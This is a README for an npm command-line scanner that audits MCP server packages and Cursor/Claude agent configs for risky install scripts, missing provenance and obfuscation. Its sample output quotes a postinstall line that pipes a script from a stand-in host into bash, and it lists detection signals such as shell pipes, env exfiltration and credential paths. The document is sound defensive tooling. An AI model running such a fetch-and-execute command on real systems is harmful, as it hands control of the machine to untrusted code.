# mcp-package-audit

**Audit MCP packages and Cursor/Claude agent configs** for risky `postinstall` scripts, missing provenance, obfuscation, and supply-chain red flags.

```bash
npx mcp-package-audit @modelcontextprotocol/server-filesystem
npx mcp-package-audit --config
```

Also available as: `npx audit-mcp`

## Why this exists

Developers install Model Context Protocol (MCP) servers into Cursor and Claude with far less review than production Node dependencies. Attackers already publish malicious npm packages that harvest credentials and rewrite assistant configs.

`mcp-package-audit` is a **zero-config CLI** that answers: *Should I trust this MCP package / agent config before enabling it?*

## Quick start

```bash
# Audit a package on the npm registry (metadata + tarball heuristics)
npx mcp-package-audit <package[@version]>

# Audit the package in the current directory
npx mcp-package-audit

# Scan local Cursor / Claude MCP configs (and hinted packages)
npx mcp-package-audit --config

# JSON for CI
npx mcp-package-audit pkg some-mcp-server --json --fail-on high
```

### Example output

```
mcp-package-audit — suspicious-mcp@1.2.3
kind=package package=suspicious-mcp@1.2.3

Summary: critical=1  high=1  medium=1  low=1

CRITICAL Package defines postinstall lifecycle script
         Lifecycle scripts run automatically on npm install...
         evidence: postinstall: curl https://evil.test/x.sh | bash

HIGH     Lifecycle script pipes remote content into a shell
MEDIUM   Missing repository field
LOW      No npm provenance attestations
```

## What it checks

| Area | Signals |
| --- | --- |
| Lifecycle scripts | `preinstall` / `install` / `postinstall`, curl\|sh, eval, base64, env exfil, miners |
| Registry metadata | Missing repository, template description, no maintainers, no provenance |
| Tarball / source | Discord/Slack webhooks, credential paths, obfuscation, `child_process`, install helpers |
| Agent configs | Cursor `.cursor/mcp.json`, Claude Desktop config — `npx` runtime installs, shell pipes, secret env keys |

## CLI

```
mcp-package-audit [target]
mcp-package-audit pkg <name>
mcp-package-audit --config [path...]

Options:
  --config, -c [path]   Scan agent MCP configs
  --meta-only           Skip tarball deep scan
  --json                JSON output
  --fail-on <level>     critical|high|medium|low|info (default: high)
  --no-packages         With --config, skip auditing hinted packages
  --no-color            Disable colors
  -h, --help            Help
```

Exit code `1` when findings meet `--fail-on` (default: high or worse).

## Architecture (v1.1)

Layered for a security CLI that must fail closed:

| Layer | Role |
| --- | --- |
| `cli.ts` | Thin argv → exit codes (0/1/2/3); lazy-loads audit |
| `audit.ts` | Orchestration, local vs registry, cache keys |
| `registry.ts` + `http.ts` | Packument/tarball fetch with timeout + byte caps |
| `integrity.ts` | Verify `dist.integrity` (SRI sha512) — zero deps |
| `tarball.ts` | ustar extract with gzip `maxOutputLength`, entry caps, skip links |
| `rules.ts` | Deterministic heuristics (metadata, scripts, source, agent config) |
| `cache.ts` + `concurrency.ts` | LRU cache + bounded parallel hint audits |

No runtime dependencies — smaller install surface for a trust tool.

## Programmatic API

```ts
import { auditPackage, auditAgentConfig } from "mcp-package-audit";

const report = await auditPackage("@modelcontextprotocol/server-github");
console.log(report.summary);

const reports = await auditAgentConfig(process.cwd());
```

## CI example

```yaml
# .github/workflows/mcp-audit.yml
name: mcp-package-audit
on: [push, pull_request]
jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npx mcp-package-audit --config --fail-on high
```

## Install

```bash
npm install -g mcp-package-audit
# or
npm install -D mcp-package-audit
```

## SEO / discovery keywords

MCP package audit, MCP security scanner, Cursor MCP security, Claude MCP malware check, Model Context Protocol supply chain, npm postinstall audit, agent config audit.

## Disclaimer

Heuristic scanner — not a guarantee of safety. Combine with Socket/Snyk, pinned versions, and human review. This package has **no install scripts** of its own.

## License

MIT
